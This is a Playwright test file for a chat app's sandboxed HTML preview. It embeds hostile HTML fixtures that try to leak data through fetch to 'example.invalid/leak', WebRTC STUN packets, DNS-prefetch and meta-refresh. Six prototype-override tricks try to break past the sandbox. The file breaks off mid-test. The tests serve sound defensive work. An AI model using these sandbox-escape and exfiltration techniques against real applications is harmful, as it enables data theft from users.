import { preparePairing } from "./fixtures/pairing-invite.js";
import { test, expect, type Locator, type Page } from "@playwright/test";
import { createHash, randomBytes } from "node:crypto";
import { createSocket } from "node:dgram";
import { createServer } from "node:http";
import { mkdir, mkdtemp, readFile, rm, writeFile } from "node:fs/promises";
import os from "node:os";
import path from "node:path";
import { HubServer } from "../../src/hub/server.js";
import { hashSecret } from "../../src/hub/auth.js";
import { prepareHtmlPreviewDocument } from "../src/html-preview.js";
import { showDisconnectedBots, enterMobileChat, selectConversation, waitForClientOnline } from "./fixtures/mobile.js";
import { openFilesTab } from "./fixtures/side-panel.js";

test.use({ serviceWorkers: "block" });

const DEMO_HTML = `<!doctype html>
<html lang="zh" class="demo-theme">
<head>
  <meta charset="utf-8">
  <meta name="viewport" content="width=device-width,initial-scale=1">
  <title>季度数据简报</title>
  <style>
    * { box-sizing: border-box; }
    body { margin: 0; padding: 20px; font-family: system-ui, -apple-system, sans-serif; background: #f8fafc; color: #0f172a; }
    .card { max-width: 560px; margin: 0 auto; padding: 20px; border-radius: 14px; background: #ffffff; border: 1px solid #e2e8f0; box-shadow: 0 4px 16px rgba(15, 23, 42, 0.06); }
    h1 { margin: 0 0 8px; font-size: 20px; }
    p { margin: 0 0 16px; color: #475569; line-height: 1.6; }
    .meter { display: flex; align-items: center; gap: 12px; }
    button { padding: 8px 14px; border: 0; border-radius: 8px; background: #2563eb; color: #fff; font-weight: 600; cursor: pointer; }
    output { font-variant-numeric: tabular-nums; font-weight: 600; }
  </style>
</head>
<body>
  <main class="card">
    <h1>季度运营总览</h1>
    <p>包含中文排版、卡片阴影与本地交互脚本的独立 HTML 文件。</p>
    <div class="meter">
      <button id="inc" type="button">点击计数</button>
      <output id="count">计数：0</output>
    </div>
  </main>
  <script>
    let count = 0;
    const btn = document.getElementById("inc");
    const out = document.getElementById("count");
    btn.addEventListener("click", () => {
      count += 1;
      out.textContent = "计数：" + count;
    });
  </script>
</body>
</html>
`;

const WORKSPACE_HTML = `<!doctype html>
<html lang="zh" class="ws-report">
<head>
  <meta charset="utf-8">
  <title>工作区页面</title>
  <style>
    body { margin: 0; padding: 18px; font-family: system-ui, sans-serif; background: #ffffff; color: #1e293b; }
    .banner { padding: 14px 16px; border-radius: 10px; background: #eef2ff; border: 1px solid #c7d2fe; }
    h2 { margin: 0 0 6px; font-size: 17px; }
    button { margin-top: 10px; padding: 6px 12px; border: 0; border-radius: 6px; background: #4f46e5; color: #fff; cursor: pointer; }
  </style>
</head>
<body>
  <section class="banner">
    <h2>工作区 HTML 实时预览</h2>
    <p id="ws-status">初始状态</p>
    <button id="ws-toggle" type="button">切换状态</button>
  </section>
  <script>
    document.getElementById("ws-toggle").addEventListener("click", () => {
      document.getElementById("ws-status").textContent = "已交互更新";
    });
  </script>
</body>
</html>
`;

const previewDialog = (page: Page) => page.getByRole("dialog", { name: "文件预览", exact: true });
// Scripts stay off until 运行脚本: the static preview is the sandbox="" frame itself;
// after opting in, the guest is the srcdoc frame inside the relay shell.
const staticFrame = (scope: Locator) => scope.frameLocator("iframe.html-preview-frame");
const guestFrame = (scope: Locator) => scope.frameLocator("iframe.html-preview-frame").frameLocator("iframe");

async function pairClient(page: Page, hub: HubServer) {
  await page.goto(hub.url);
  await preparePairing(page, hub);
  await page.getByRole("button", { name: "配对此设备", exact: true }).click();
  await hub.auth.approve(await page.getByLabel("配对码", { exact: true }).innerText(), "local-owner");
  await page.getByLabel("配对码", { exact: true }).waitFor({ state: "hidden" });
  await waitForClientOnline(page);
  await showDisconnectedBots(page);
}

for (const viewport of [
  { name: "desktop-1360", width: 1360, height: 900 },
  { name: "phone-390", width: 390, height: 844 },
  { name: "phone-320", width: 320, height: 700 },
  { name: "landscape-844x390", width: 844, height: 390 },
]) {
  test(`chat HTML attachment previews, toggles Preview/Source, reloads, and preserves bytes (${viewport.name})`, async ({ page }, info) => {
    await page.setViewportSize({ width: viewport.width, height: viewport.height });
    const root = await mkdtemp(path.join(os.tmpdir(), "html-preview-chat-"));
    const hub = await HubServer.start({ stateDir: root, clientDir: path.resolve("dist") });
    try {
      await hub.store.db.run("INSERT INTO bots(id,name,secret_hash) VALUES('alpha','预览助手','synthetic-html-preview')");
      const chat = await hub.store.createConversation("owner", ["alpha"], "HTML 预览测试", "html_preview");
      const bytes = Buffer.from(DEMO_HTML, "utf8");
      const attachmentId = await hub.attachments.importForBot(
        "alpha",
        { conversationId: chat.id, name: "report.html", size: bytes.length, mime: "text/html", sha256: createHash("sha256").update(bytes).digest("hex") },
        bytes,
      );
      await hub.store.publishBotMessage("alpha", {
        conversationId: chat.id,
        blocks: [{ type: "file", attachmentId, name: "report.html", mime: "text/html", size: bytes.length }],
        status: "complete",
      });

      const svgBytes = Buffer.from('<svg xmlns="http://www.w3.org/2000/svg"><script>window.pwned=true</script></svg>', "utf8");
      const svgId = await hub.attachments.importForBot(
        "alpha",
        { conversationId: chat.id, name: "fake.svg", size: svgBytes.length, mime: "image/svg+xml", sha256: createHash("sha256").update(svgBytes).digest("hex") },
        svgBytes,
      );
      await hub.store.publishBotMessage("alpha", {
        conversationId: chat.id,
        blocks: [{ type: "file", attachmentId: svgId, name: "fake.svg", mime: "image/svg+xml", size: svgBytes.length }],
        status: "complete",
      });

      await pairClient(page, hub);
      await enterMobileChat(page, "HTML 预览测试");

      await page.getByRole("region", { name: "report.html", exact: true }).getByRole("button", { name: /^预览(?: |$)/ }).click();
      const dialog = previewDialog(page);
      await expect(dialog).toBeVisible();

      const outerFrame = dialog.locator("iframe.html-preview-frame");
      const runScripts = dialog.getByRole("button", { name: "运行脚本", exact: true });
      // Opens static: no relay, no script, and the page's own button does nothing.
      await expect(outerFrame).toHaveAttribute("sandbox", "");
      await expect(outerFrame).not.toHaveAttribute("src");
      await expect(outerFrame).toHaveAttribute("referrerpolicy", "no-referrer");
      await expect(runScripts).toHaveAttribute("aria-pressed", "false");
      await expect(staticFrame(dialog).getByRole("heading", { name: "季度运营总览", exact: true })).toBeVisible();
      await staticFrame(dialog).locator("#inc").click();
      await expect(staticFrame(dialog).locator("#count")).toHaveText("计数：0");

      await runScripts.click();
      await expect(runScripts).toHaveAttribute("aria-pressed", "true");
      await expect(outerFrame).toHaveAttribute("sandbox", "allow-scripts");
      await expect(outerFrame).toHaveAttribute("src", /\/html-preview-sandbox\.html$/);
      await expect(outerFrame).toHaveAttribute("referrerpolicy", "no-referrer");

      const guest = guestFrame(dialog);
      await expect(guest.getByRole("heading", { name: "季度运营总览", exact: true })).toBeVisible();
      await expect(guest.locator("#count")).toHaveText("计数：0");

      // Verify <html> lang & class preservation inside the sandboxed document.
      await expect.poll(async () => {
        const frame = page.frames().find(f => f.url() === "about:srcdoc");
        if (!frame) return null;
        return frame.evaluate(() => ({ lang: document.documentElement.lang, cls: document.documentElement.className }));
      }).toEqual({ lang: "zh", cls: "demo-theme" });

      // Interactive inline script works inside the sandboxed iframe.
      await guest.locator("#inc").click();
      await expect(guest.locator("#count")).toHaveText("计数：1");

      // Layout sanity: no horizontal overflow on .file-preview.
      expect(await dialog.locator(".file-preview").evaluate(el => el.scrollWidth <= el.clientWidth)).toBe(true);
      await page.screenshot({ path: info.outputPath(`chat-preview-${viewport.name}.png`), animations: "disabled" });

      if (viewport.name === "desktop-1360") {
        // Also verify dark theme contrast on desktop.
        await page.evaluate(() => { document.documentElement.dataset.theme = "dark"; });
        await page.screenshot({ path: info.outputPath("chat-preview-desktop-dark.png"), animations: "disabled" });
        await page.evaluate(() => { document.documentElement.dataset.theme = "light"; });
      }

      // Clicking 刷新 resets interactive script state.
      await dialog.getByRole("button", { name: "刷新", exact: true }).click();
      await expect(guest.locator("#count")).toHaveText("计数：0");

      // Toggling 源码 shows raw HTML source; toggling back restores rendered preview.
      await dialog.getByRole("button", { name: "源码", exact: true }).click();
      await expect(dialog.locator("pre.html-preview-source")).toContainText("<!doctype html>");
      await expect(dialog.locator("pre.html-preview-source")).toContainText("季度运营总览");
      await expect(dialog.locator("iframe.html-preview-frame")).toHaveCount(0);
      if (viewport.name === "desktop-1360") {
        await page.screenshot({ path: info.outputPath("chat-source-desktop.png"), animations: "disabled" });
      }
      await dialog.getByRole("button", { name: "预览", exact: true }).click();
      await expect(runScripts).toHaveAttribute("aria-pressed", "true");
      await expect(guest.getByRole("heading", { name: "季度运营总览", exact: true })).toBeVisible();

      // 另存为 preserves byte-for-byte original HTML.
      const download = page.waitForEvent("download");
      await dialog.getByRole("button", { name: "另存为", exact: true }).click();
      expect(await readFile((await (await download).path())!)).toEqual(bytes);

      await dialog.getByRole("button", { name: "关闭", exact: true }).click();
      await expect(dialog).toHaveCount(0);

      // Reopening the preview starts static again.
      await page.getByRole("region", { name: "report.html", exact: true }).getByRole("button", { name: /^预览(?: |$)/ }).click();
      await expect(dialog.locator("iframe.html-preview-frame")).toHaveAttribute("sandbox", "");
      await expect(runScripts).toHaveAttribute("aria-pressed", "false");
      await dialog.getByRole("button", { name: "关闭", exact: true }).click();
      await expect(dialog).toHaveCount(0);

      // SVG stays escaped text, never rendered as an HTML iframe.
      await page.getByRole("region", { name: "fake.svg", exact: true }).getByRole("button", { name: /^预览(?: |$)/ }).click();
      await expect(dialog).toBeVisible();
      await expect(dialog.locator("iframe.html-preview-frame")).toHaveCount(0);
      await expect(dialog.locator("pre")).toContainText("<svg");
      expect(await page.evaluate(() => (window as unknown as { pwned?: unknown }).pwned)).toBeUndefined();
      await dialog.getByRole("button", { name: "关闭", exact: true }).click();
    } finally {
      await page.close();
      await hub.close();
      await rm(root, { recursive: true, force: true });
    }
  });
}

test("sandboxed HTML blocks comment smuggling, WebRTC/UDP STUN, nested srcdoc recovery, DNS-prefetch/meta overrides, host access, storage access, and external network requests", async ({ page }) => {
  await page.setViewportSize({ width: 1360, height: 900 });
  let trapHits = 0;
  const trap = createServer((_req, res) => { trapHits += 1; res.writeHead(200); res.end("trap"); });
  await new Promise<void>(resolve => trap.listen(0, "127.0.0.1", () => resolve()));
  const trapPort = (trap.address() as { port: number }).port;

  let stunPackets = 0;
  const stunTrap = createSocket("udp4");
  stunTrap.on("message", () => { stunPackets += 1; });
  await new Promise<void>(resolve => stunTrap.bind(0, "127.0.0.1", () => resolve()));
  const stunPort = stunTrap.address().port;

  const hostileHtml = `<!-- <head> --><html lang="zh" class="demo-theme"><head>
    <title>Hostile</title>
    <meta http-equiv="x-dns-prefetch-control" content="on">
    <meta name="referrer" content="unsafe-url">
    <meta http-equiv="refresh" content="0;url=http://127.0.0.1:${trapPort}/refresh">
    <base href="http://127.0.0.1:${trapPort}/">
    <link rel="dns-prefetch" href="//dns-leak.invalid">
    <link rel="preconnect" href="https://preconnect-leak.invalid">
  </head><body>
    <h1>安全隔离测试</h1>
    <img src="http://127.0.0.1:${trapPort}/track.png" alt="local-trap">
    <img src="https://example.invalid/track.png" alt="remote-trap">
    <iframe srcdoc="<script>parent.__staticIframeRtc = typeof window.RTCPeerConnection;</script>"></iframe>
    <template id="tpl"><iframe srcdoc="<script>1</script>"></iframe><link rel="dns-prefetch" href="//tpl.invalid"><p>tpl-ok</p></template>
    <div id="sink"></div>
    <pre id="probe">running</pre>
    <script>
      (async () => {
        const result = {
          origin: location.origin,
          lang: document.documentElement.lang,
          cls: document.documentElement.className,
          parentBlocked: false,
          topBlocked: false,
          storageBlocked: false,
          fetchBlocked: false,
          rtcType: typeof window.RTCPeerConnection,
          webkitRtcType: typeof window.webkitRTCPeerConnection,
          rtcDataChannelType: typeof window.RTCDataChannel,
          rtcConfigurable: Object.getOwnPropertyDescriptor(window, "RTCPeerConnection")?.configurable ?? null,
          rtcCtorBlocked: false,
          workerBlocked: false,
          dnsPrefetchMetaValues: [...document.querySelectorAll('meta[http-equiv="x-dns-prefetch-control" i]')].map(m => m.getAttribute("content")),
          referrerMetaValues: [...document.querySelectorAll('meta[name="referrer" i]')].map(m => m.getAttribute("content")),
          refreshMetaCount: document.querySelectorAll('meta[http-equiv="refresh" i]').length,
          baseCount: document.querySelectorAll("base").length,
          resourceHintLinkCount: document.querySelectorAll('link[rel*="dns-prefetch" i], link[rel*="preconnect" i]').length,
          staticIframeCount: document.querySelectorAll("iframe").length,
          templateBlockedCount: document.getElementById("tpl")?.content.querySelectorAll("iframe, link").length ?? -1,
          nestedSrcdocBlocked: false,
          dynamicDomBlocked: false,
        };
        try { void parent.document.cookie; } catch { result.parentBlocked = true; }
        try { window.top.pwned = true; result.topBlocked = window.top.pwned !== true; } catch { result.topBlocked = true; }
        try { void window.localStorage.getItem("x"); } catch { result.storageBlocked = true; }
        try {
          await fetch("https://example.invalid/leak");
        } catch {
          result.fetchBlocked = true;
        }
        try {
          await fetch("http://127.0.0.1:${trapPort}/leak");
          result.fetchBlocked = false;
        } catch {
          // blocked by CSP connect-src 'none'
        }
        try {
          const pc = new window.RTCPeerConnection({ iceServers: [{ urls: "stun:127.0.0.1:${stunPort}" }] });
          pc.createDataChannel("leak");
          await pc.setLocalDescription(await pc.createOffer());
        } catch {
          result.rtcCtorBlocked = true;
        }
        result.workerBlocked = await new Promise((resolve) => {
          try {
            const blob = new Blob(["postMessage('worker-ran');"], { type: "text/javascript" });
            const worker = new Worker(URL.createObjectURL(blob));
            const timer = setTimeout(() => { worker.terminate(); resolve(true); }, 250);
            worker.onmessage = () => { clearTimeout(timer); worker.terminate(); resolve(false); };
            worker.onerror = () => { clearTimeout(timer); worker.terminate(); resolve(true); };
          } catch {
            resolve(true);
          }
        });

        // Attempt dynamic nested iframe / srcdoc WebRTC recovery across DOM sinks.
        const stunPayload = "<scr" + "ipt>try{parent.__recoveredRtc=typeof window.RTCPeerConnection;const p=new RTCPeerConnection({iceServers:[{urls:'stun:127.0.0.1:${stunPort}'}]});p.createDataChannel('x');p.createOffer().then(o=>p.setLocalDescription(o));}catch{}</scr" + "ipt>";
        const f1 = document.createElement("iframe");
        f1.srcdoc = stunPayload;
        f1.setAttribute("srcdoc", stunPayload);
        document.body.appendChild(f1);

        const sink = document.getElementById("sink");
        sink.innerHTML = '<iframe srcdoc="' + stunPayload.replace(/"/g, "&quot;") + '"></iframe><link rel="dns-prefetch" href="//dyn.invalid"><meta name="referrer" content="unsafe-url">';
        sink.insertAdjacentHTML("beforeend", '<iframe srcdoc="' + stunPayload.replace(/"/g, "&quot;") + '"></iframe>');
        const range = document.createRange();
        range.selectNodeContents(sink);
        sink.appendChild(range.createContextualFragment('<iframe srcdoc="' + stunPayload.replace(/"/g, "&quot;") + '"></iframe>'));
        const f2 = document.createElement("iframe");
        range.insertNode(f2);

        const dynLink = document.createElement("link");
        dynLink.rel = "dns-prefetch";
        dynLink.href = "//dyn-prop.invalid";
        document.head.appendChild(dynLink);
        const dynMeta = document.createElement("meta");
        dynMeta.setAttribute("http-equiv", "refresh");
        dynMeta.setAttribute("content", "0;url=http://127.0.0.1:${trapPort}/dyn-refresh");
        document.head.appendChild(dynMeta);

        await new Promise(resolve => setTimeout(resolve, 120));
        result.nestedSrcdocBlocked = (
          f1.srcdoc === ""
          && f1.contentWindow === null
          && !f1.isConnected
          && !f2.isConnected
          && window.frames.length === 0
          && document.querySelectorAll("iframe").length === 0
          && window.__staticIframeRtc === undefined
          && window.__recoveredRtc === undefined
        );
        result.dynamicDomBlocked = (
          document.querySelectorAll('link[rel*="dns-prefetch" i]').length === 0
          && document.querySelectorAll('meta[http-equiv="refresh" i]').length === 0
          && document.querySelectorAll('meta[name="referrer" i]').length === 1
        );
        document.getElementById("probe").textContent = JSON.stringify(result);
      })();
    </script>
  </body></html>`;

  const root = await mkdtemp(path.join(os.tmpdir(), "html-preview-security-"));
  const hub = await HubServer.start({ stateDir: root, clientDir: path.resolve("dist") });
  const networkResponses: string[] = [];
  const nonCspExternalRequests: string[] = [];
  page.on("response", response => networkResponses.push(response.url()));
  page.on("requestfinished", request => {
    const url = request.url();
    if (/^https?:/.test(url) && new URL(url).hostname !== "127.0.0.1") {
      nonCspExternalRequests.push(url);
    }
  });
  page.on("requestfailed", request => {
    const url = request.url();
    if (/^https?:/.test(url) && new URL(url).hostname !== "127.0.0.1" && request.failure()?.errorText !== "csp") {
      nonCspExternalRequests.push(`${url} (${request.failure()?.errorText ?? "unknown"})`);
    }
  });

  try {
    await hub.store.db.run("INSERT INTO bots(id,name,secret_hash) VALUES('alpha','安全助手','synthetic-html-sec')");
    const chat = await hub.store.createConversation("owner", ["alpha"], "HTML 安全测试", "html_sec");
    const bytes = Buffer.from(hostileHtml, "utf8");
    const attachmentId = await hub.attachments.importForBot(
      "alpha",
      { conversationId: chat.id, name: "hostile.htm", size: bytes.length, mime: "text/html", sha256: createHash("sha256").update(bytes).digest("hex") },
      bytes,
    );
    await hub.store.publishBotMessage("alpha", {
      conversationId: chat.id,
      blocks: [{ type: "file", attachmentId, name: "hostile.htm", mime: "text/html", size: bytes.length }],
      status: "complete",
    });

    await pairClient(page, hub);
    await enterMobileChat(page, "HTML 安全测试");

    await page.getByRole("region", { name: "hostile.htm", exact: true }).getByRole("button", { name: /^预览(?: |$)/ }).click();
    const dialog = previewDialog(page);
    await expect(dialog).toBeVisible();

    const outer = dialog.locator("iframe.html-preview-frame");
    // Static by default: none of the hostile markup's script runs, so the probe never starts and nothing leaves.
    await expect(outer).toHaveAttribute("sandbox", "");
    await expect(staticFrame(dialog).getByRole("heading", { name: "安全隔离测试", exact: true })).toBeVisible();
    await page.waitForTimeout(500);
    await expect(staticFrame(dialog).locator("#probe")).toHaveText("running");
    expect(trapHits).toBe(0);
    expect(stunPackets).toBe(0);

    // Opting in runs it inside the hardened relay; every check below holds there.
    await dialog.getByRole("button", { name: "运行脚本", exact: true }).click();
    await expect(outer).toHaveAttribute("sandbox", "allow-scripts");
    const outerSandbox = await outer.getAttribute("sandbox");
    expect(outerSandbox).not.toContain("allow-same-origin");
    expect(outerSandbox).not.toContain("allow-top-navigation");
    expect(outerSandbox).not.toContain("allow-popups");
    expect(outerSandbox).not.toContain("allow-forms");
    expect(outerSandbox).not.toContain("allow-modals");

    const inner = dialog.frameLocator("iframe.html-preview-frame").locator("iframe");
    await expect(inner).toHaveAttribute("sandbox", "allow-scripts");

    const guest = guestFrame(dialog);
    await expect(guest.locator("#probe")).not.toHaveText("running");
    const probeText = await guest.locator("#probe").textContent();
    expect(JSON.parse(probeText ?? "{}")).toEqual({
      origin: "null",
      lang: "zh",
      cls: "demo-theme",
      parentBlocked: true,
      topBlocked: true,
      storageBlocked: true,
      fetchBlocked: true,
      rtcType: "undefined",
      webkitRtcType: "undefined",
      rtcDataChannelType: "undefined",
      rtcConfigurable: false,
      rtcCtorBlocked: true,
      workerBlocked: true,
      dnsPrefetchMetaValues: ["off"],
      referrerMetaValues: ["no-referrer"],
      refreshMetaCount: 0,
      baseCount: 0,
      resourceHintLinkCount: 0,
      staticIframeCount: 0,
      templateBlockedCount: 0,
      nestedSrcdocBlocked: true,
      dynamicDomBlocked: true,
    });

    expect(await page.evaluate(() => (window as unknown as { pwned?: unknown }).pwned)).toBeUndefined();
    expect(trapHits).toBe(0);
    expect(stunPackets).toBe(0);
    expect(nonCspExternalRequests).toEqual([]);
    expect(networkResponses.every(url => !/^https?:/.test(url) || new URL(url).hostname === "127.0.0.1")).toBe(true);
  } finally {
    await page.close();
    await hub.close();
    await new Promise<void>(resolve => trap.close(() => resolve()));
    stunTrap.close();
    await rm(root, { recursive: true, force: true });
  }
});

test("guest lockdown holds when the guest overrides the built-ins it relies on", async ({ page }) => {
  let stunPackets = 0;
  const stunTrap = createSocket("udp4");
  stunTrap.on("message", () => { stunPackets += 1; });
  await new Promise<void>(resolve => stunTrap.bind(0, "127.0.0.1", () => resolve()));
  const stunPort = stunTrap.address().port;
  const relay = await readFile(path.resolve("public/html-preview-sandbox.html"), "utf8");
  const server = createServer((req, res) => {
    res.writeHead(200, { "Content-Type": "text/html" });
    res.end(req.url === "/html-preview-sandbox.html" ? relay : "<!doctype html><title>host</title>");
  });
  await new Promise<void>(resolve => server.listen(0, "127.0.0.1", () => resolve()));
  const origin = `http://127.0.0.1:${(server.address() as { port: number }).port}`;

  const nested = `<script>try{const p=new RTCPeerConnection({iceServers:[{urls:"stun:127.0.0.1:${stunPort}"}]});p.createDataChannel("x");p.createOffer().then(o=>p.setLocalDescription(o));}catch{}</script>`;
  const srcdoc = JSON.stringify(nested).replace(/<\//g, "<\\/");
  const markup = JSON.stringify(`<iframe srcdoc="${nested.replace(/"/g, "&quot;")}"></iframe>`).replace(/<\//g, "<\\/");
  const attacks: Record<string, string> = {
    "Function.prototype.call": `const nodeType=Object.getOwnPropertyDescriptor(Node.prototype,"nodeType").get,realApply=Reflect.apply;Function.prototype.call=function(fn,self,...args){return fn===nodeType?0:realApply(fn,self,args);};const f=document.createElement("iframe");f.setAttribute("srcdoc",${srcdoc});document.body.appendChild(f);`,
    "RegExp.prototype.exec": `RegExp.prototype.exec=()=>null;document.write(${markup});`,
    "NodeList.prototype.length": `Object.defineProperty(NodeList.prototype,"length",{get:()=>0,configurable:true});const d=document.createElement("div");d.innerHTML=${markup};document.body.appendChild(d);`,
    "global String": `window.String=()=>"div";const f=document.createElement("iframe");f.setAttribute("srcdoc",${srcdoc});document.body.appendChild(f);`,
    "stateful toString": `document.designMode="on";let n=0;const cmd={toString:()=>(n++?"insertHTML":"bold")};const r=document.createRange();r.selectNodeContents(document.body);getSelection().removeAllRanges();getSelection().addRange(r);document.execCommand(cmd,false,${markup});`,
    "RegExp.prototype[Symbol.split]": `RegExp.prototype[Symbol.split]=()=>["stylesheet"];const l=document.createElement("link");l.href="https://dns-leak.invalid/";document.head.appendChild(l);l.rel="dns-prefetch";l.setAttribute("rel","preconnect");`,
  };

  try {
    for (const [name, attack] of Object.entries(attacks)) {
      const guest = `<!doctype html><html><head><title>t</title></head><body><p>guest</p><script>try{${attack}}catch{}`
        + `setTimeout(()=>top.postMessage({tag:"probe",frames:window.frames.length,resourceHint:document.querySelector('link[rel~="dns-prefetch" i],link[rel~="preconnect" i]')!==null},"*"),300);</script></body></html>`;
      await page.goto(origin);
      const report = await page.evaluate(async (doc) => {
        const frame = document.createElement("iframe");
        frame.setAttribute("sandbox", "allow-scripts");
        frame.src = "/html-preview-sandbox.html";
        const probe = new Promise(resolve => addEventListener("message", event => { if (event.data?.tag === "probe") resolve(event.data); }));
        const ready = new Promise<void>(resolve => addEventListener("message", event => {
          if (event.source === frame.contentWindow && event.data?.type === "tarobird-html-preview-shell-ready") resolve();
        }));
        document.body.appendChild(frame);
        await ready;
        frame.contentWindow!.postMessage({ type: "tarobird-html-preview-init", document: doc, title: "probe" }, "*");
        return await probe;
      }, prepareHtmlPreviewDocument(guest, { allowScripts: true }));
      expect(report, name).toEqual({ tag: "probe", frames: 0, resourceHint: false });
    }
    await page.waitForTimeout(1500);
    expect(stunPackets).toBe(0);
  } finally {
    await new Promise<void>(resolve => server.close(() => resolve()));
    stunTrap.close();
  }
});

test("composer draft HTML attachment previews before sending with Preview/Source toggle", async ({ page }) => {
  await page.setViewportSize({ width: 1360, height: 900 });
  const root = await mkdtemp(path.join(os.tmpdir(), "html-preview-draft-"));
  const hub = await HubServer.start({ stateDir: root, clientDir: path.resolve("dist") });
  try {
    await hub.store.db.run("INSERT INTO bots(id,name,secret_hash) VALUES('alpha','草稿助手','synthetic-html-draft')");
    const chat = await hub.store.createConversation("owner", ["alpha"], "草稿 HTML 预览", "html_draft");
    await pairClient(page, hub);
    await enterMobileChat(page, "草稿 HTML 预览");

    await page.locator('input[type="file"][multiple]').setInputFiles({
      name: "draft-card.html",
      mimeType: "text/html",
      buffer: Buffer.from(DEMO_HTML, "utf8"),
    });
    const draftButton = page.getByRole("button", { name: "预览 draft-card.html", exact: true });
    await draftButton.click();

    const draft = page.getByRole("dialog", { name: "附件预览", exact: true });
    await expect(draft).toBeVisible();
    await expect(draft.locator("iframe.html-preview-frame")).toHaveAttribute("sandbox", "");
    await expect(staticFrame(draft).getByRole("heading", { name: "季度运营总览", exact: true })).toBeVisible();
    await draft.getByRole("button", { name: "运行脚本", exact: true }).click();
    await expect(draft.locator("iframe.html-preview-frame")).toHaveAttribute("sandbox", "allow-scripts");
    const guest = guestFrame(draft);
    await expect(guest.getByRole("heading", { name: "季度运营总览", exact: true })).toBeVisible();

    await draft.getByRole("button", { name: "源码", exact: true }).click();
    await expect(draft.locator("pre.html-preview-source")).toContainText("季度运营总览");
    await draft.getByRole("button", { name: "预览", exact: true }).click();
    await expect(guest.getByRole("heading", { name: "季度运营总览", exact: true })).toBeVisible();

    await draft.getByRole("button", { name: "关闭", exact: true }).click();
    await expect(draft).toHaveCount(0);
    expect((await hub.store.snapshot("owner", chat.id)).messages).toHaveLength(0);
  } finally {
    await page.close();
    await hub.close();
    await rm(root, { recursive: true, force: true });
  }
});

test("Workspace Files panel renders HTML preview by default and toggles cleanly to syntax-highlighted Source", async ({ page }, info) => {
  await page.setViewportSize({ width: 1360, height: 900 });
  const root = await mkdtemp(path.join(os.tmpdir(), "html-preview-workspace-"));
  const stateDir = path.join(root, "hub");
  const ws = path.join(root, "workspace");
  await mkdir(ws, { recursive: true });
  await writeFile(path.join(ws, "preview-demo.html"), WORKSPACE_HTML);

  const botState = path.join(stateDir, "bots", "bot_ws");
  await mkdir(botState, { recursive: true });
  await writeFile(path.join(botState, "config.json"), JSON.stringify({ workspacePath: ws }));

  const hub = await HubServer.start({ stateDir, clientDir: path.resolve("dist") });
  (hub as unknown as { botManager: unknown }).botManager = {
    owns: async (id: string) => id === "bot_ws",
    beginShutdown: () => {},
    close: async () => {},
    shutdownComplete: true,
  };
  await hub.store.db.run(
    "INSERT INTO bots(id,name,secret_hash,engine,online) VALUES('bot_ws','Designer',?,'claude',1)",
    [hashSecret(randomBytes(16).toString("hex"))],
  );
  const conv = await hub.store.createConversation("owner", ["bot_ws"], "工作区 HTML 对话", "ws_html");

  try {
    await pairClient(page, hub);
    await selectConversation(page, conv.title);
    await openFilesTab(page);

    const panel = page.locator("aside.workspace-files-panel");
    await expect(panel).toBeVisible();
    await panel.locator(".wf-row", { hasText: "preview-demo.html" }).locator(".wf-row-main").click();

    // Rendered preview is active by default, with no duplicate HtmlReader toolbar inside wf-preview.
    await expect(panel.locator(".html-reader-toolbar")).toHaveCount(0);
    await expect(panel.locator("iframe.html-preview-frame")).toHaveAttribute("sandbox", "");
    await expect(staticFrame(panel).getByRole("heading", { name: "工作区 HTML 实时预览", exact: true })).toBeVisible();
    await panel.locator(".wf-preview-bar").getByRole("button", { name: "运行脚本", exact: true }).click();
    await expect(panel.locator("iframe.html-preview-frame")).toHaveAttribute("sandbox", "allow-scripts");
    const guest = guestFrame(panel);
    await expect(guest.getByRole("heading", { name: "工作区 HTML 实时预览", exact: true })).toBeVisible();
    await expect(guest.locator("#ws-status")).toHaveText("初始状态");

    // Interactive script works and 刷新 resets state.
    await guest.locator("#ws-toggle").click();
    await expect(guest.locator("#ws-status")).toHaveText("已交互更新");
    await page.screenshot({ path: info.outputPath("workspace-html-preview.png"), animations: "disabled" });

    await panel.locator(".wf-preview-bar").getByRole("button", { name: "刷新", exact: true }).click();
    await expect(guest.locator("#ws-status")).toHaveText("初始状态");

    // Toggling 源码 shows syntax-highlighted CodeBlock; toggling 渲染 restores HTML preview.
    await panel.locator(".wf-preview-bar").getByRole("button", { name: "源码", exact: true }).click();
    await expect(panel.locator("iframe.html-preview-frame")).toHaveCount(0);
    await expect(panel.locator(".wf-code-block pre")).toContainText("工作区 HTML 实时预览");

    await panel.locator(".wf-preview-bar").getByRole("button", { name: "渲染", exact: true }).click();
    await expect(guest.getByRole("heading", { name: "工作区 HTML 实时预览", exact: true })).toBeVisible();

    // Closing the Workspace Files panel unmounts the sandboxed iframe immediately,
    // and reopening restores the preview cleanly, static again.
    await guest.locator("#ws-toggle").click();
    await expect(guest.locator("#ws-status")).toHaveText("已交互更新");
    await panel.getByRole("button", { name: "关闭文件面板", exact: true }).click();
    await expect(panel).toBeHidden();
    await expect(panel.locator("iframe.html-preview-frame")).toHaveCount(0);

    await openFilesTab(page);
    await expect(panel).toBeVisible();
    await expect(panel.locator("iframe.html-preview-frame")).toHaveCount(1);
    await expect(panel.locator("iframe.html-preview-frame")).toHaveAttribute("sandbox", "");
    await expect(panel.locator(".wf-preview-bar").getByRole("button", { name: "运行脚本", exact: true })).toHaveAttribute("aria-pressed", "false");
    await expect(staticFrame(panel).getByRole("heading", { name: "工作区 HTML 实时预览", exact: true })).toBeVisible();
    await expect(staticFrame(panel).locator("#ws-status")).toHaveText("初始状态");
  } finally {
    await page.close();
    await hub.close();
    await rm(root, { recursive: true, force: true });
  }
});

test("HTML preview runs no guest script until 运行脚本, then only in the hardened relay, and starts static again for another file", async ({ page }) => {
  await page.setViewportSize({ width: 1360, height: 900 });
  let trapHits = 0;
  const trap = createServer((_req, res) => { trapHits += 1; res.writeHead(200); res.end("trap"); });
  await new Promise<void>(resolve => trap.listen(0, "127.0.0.1", () => resolve()));
  const trapPort = (trap.address() as { port: number }).port;
  let stunPackets = 0;
  const stunTrap = createSocket("udp4");
  stunTrap.on("message", () => { stunPackets += 1; });
  await new Promise<void>(resolve => stunTrap.bind(0, "127.0.0.1", () => resolve()));
  const stunPort = stunTrap.address().port;

  // Each way a page can run code reports to the App window; the script also tries a request and STUN.
  const report = (via: string) => `top.postMessage({tag:'probe',via:'${via}'},'*')`;
  const probeHtml = `<!doctype html><html><head><title>probe</title></head><body onload="${report("body-onload")}">
    <p id="marker">static</p>
    <img alt="" src="data:," onerror="${report("img-onerror")}">
    <svg onload="${report("svg-onload")}"></svg>
    <a id="js-link" href="javascript:${report("javascript-url")}">run</a>
    <script>
      document.getElementById("marker").textContent = "ran:" + typeof RTCPeerConnection;
      ${report("script")};
